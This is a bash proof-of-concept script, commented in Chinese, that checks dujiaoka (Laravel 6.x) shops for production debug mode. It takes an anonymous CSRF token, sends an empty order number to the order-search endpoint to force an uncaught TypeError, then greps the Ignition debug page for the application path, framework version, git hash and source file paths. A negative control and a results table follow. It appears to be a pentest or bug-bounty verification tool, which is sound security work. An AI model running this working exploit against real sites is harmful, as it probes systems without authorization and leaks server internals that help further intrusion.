#!/usr/bin/env bash
# =============================================================================
# 独角数卡 dujiaoka / Laravel 6.x 生产 APP_DEBUG=true
#   匿名向查单接口传空 order_sn → 未捕获 TypeError → 完整 Ignition 调试页
#
# 用法:
#   bash dujiaoka_debug_500_leak.sh <HOST>              # 正常 DNS
#   bash dujiaoka_debug_500_leak.sh <HOST> <RESOLVE_IP> # 钉源站（带 SNI）
#
# 环境要求: curl >= 7.64
# 铁律: 必须 --noproxy '*' 直连（平台 mitm 代理会改写响应 = 假阴性）；
#       串行执行，每步间隔 >=3s，全部只读。
# =============================================================================
set -u
HOST="${1:?usage: $0 <HOST> [RESOLVE_IP]}"
RES="${2:-}"
OUT="${OUT:-./dujiaoka_dbg}"
mkdir -p "$OUT"

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(curl -sS -k -4 --noproxy '*' --max-time 30 -A "$UA")
[ -n "$RES" ] && C+=(--resolve "$HOST:443:$RES")
B="https://$HOST"

echo "=== [0] 指纹（非必须）: 首页应为 Laravel（Set-Cookie XSRF-TOKEN/_session）"
"${C[@]}" -D "$OUT/root.hdr" -o /dev/null -w '[%{http_code} %{size_download}B]\n' "$B/"
grep -iE '^(set-cookie|server|x-powered-by):' "$OUT/root.hdr" || true
sleep 3

echo
echo "=== [1] 取匿名 CSRF _token（查单页）"
# dujiaoka 默认查单页为 /order-search（个别站点改名为 /order 或 /search）
"${C[@]}" -c "$OUT/cj.txt" -o "$OUT/order-search.html" \
  -w '[%{http_code} %{size_download}B]\n' "$B/order-search"
TOK=$(grep -oE 'name="_token" value="[^"]*"' "$OUT/order-search.html" 2>/dev/null \
      | head -1 | sed 's/.*value="//;s/"$//')
echo "token=${TOK:0:12}..."
if [ -z "$TOK" ]; then
  echo "[!] 未取到 _token：查单页不存在/已关闭/被 WAF 拦，或不是 dujiaoka。换 / /order /search 页面再找 form。"
  exit 1
fi
grep -oE '<form action="[^"]*search-order[^"]*"' "$OUT/order-search.html" | head -3 || true
sleep 3

echo
echo "=== [2] 主判据：空 order_sn 触发未捕获 TypeError → Ignition 调试页"
# 判据: HTTP 500 + 数十万字节 + body 含 application_path / framework_version / git.*
"${C[@]}" -b "$OUT/cj.txt" -c "$OUT/cj.txt" -o "$OUT/p_sn_empty.html" \
  -w '[%{http_code} %{size_download}B]\n' \
  -X POST "$B/search-order-by-sn" \
  --data-urlencode "_token=$TOK" --data-urlencode "order_sn="

echo "--- 泄露字段:"
grep -oE '"application_path":"[^"]*"|"framework_version":"[^"]*"|"language_version":"[^"]*"|"laravel_config_cached":(true|false)|"hash":"[0-9a-f]{40}"|"message":"[^"]*"|"tag":"[^"]*"|"remote":"[^"]*"|"isDirty":(true|false)' \
  "$OUT/p_sn_empty.html" 2>/dev/null | sort -u | head -20
echo "--- 绝对路径/源码行号（前 10 条）:"
grep -oE '/www/[^ "<]*\.php[^ "<]*' "$OUT/p_sn_empty.html" 2>/dev/null | sort -u | head -10
echo "--- 页面标题:"
grep -oE '<title>[^<]*</title>' "$OUT/p_sn_empty.html" 2>/dev/null | head -1
sleep 3

echo
echo "=== [3] 阴性对照：不存在的正常订单号应返回干净业务页（200 / 十几 KB / 「订单不存在」）"
# 若这里也返回 594KB 调试页 ⇒ 不是应用分支问题，重查步骤 2 的请求构造
"${C[@]}" -b "$OUT/cj.txt" -X POST "$B/search-order-by-sn" \
  --data-urlencode "_token=$TOK" --data-urlencode "order_sn=20261111184400123456" \
  -o "$OUT/neg.html" -w '[%{http_code} %{size_download}B]\n'
grep -oE '订单不存在|错误提示|未找到相关订单' "$OUT/neg.html" | head -3 || true

# =============================================================================
# 判读表
#   200 + 19752B 查单页含 _token                 ⇒ 可进入步骤 2
#   500 + >100KB + application_path/git.*        ⇒ APP_DEBUG 泄露成立（主结论）
#   200 + 16437B「订单不存在」                     ⇒ 阴性对照正常，证明 500 是应用层真实异常
#   500 但 <5KB 通用错误页 / 502                    ⇒ 非 Ignition 调试页，检查 vendor 组件
#   422 / 302 / 419                               ⇒ 空值校验或 CSRF 前置在位，本条不成立
#   403 全站（含静态资源）                          ⇒ 出口 IP 被边缘封禁，换节点复测
#   000 / TLS EOF                                 ⇒ 代理/TLS 问题，先 --noproxy '*' 重放
#
# 失败时的常见原因
#   · 取不到 _token：查单页改名/关闭，或站点不是 dujiaoka（看首页是否为 Laravel + 独角数卡模板）
#   · 空 order_sn 返回 200 业务页：后端补了空值校验或 APP_DEBUG=false（此时改打 /_ignition/health-check 判定组件是否在线）
#   · 是 spatie/laravel-ignition（Laravel 8/9）而非 vendor/facade/ignition：调试页版式不同，但 application_path/git 字段同样可读
#   · git 段缺失：老版本 Ignition 不采集 git，仅按 application_path + framework_version + 源码行号 判定泄露
# =============================================================================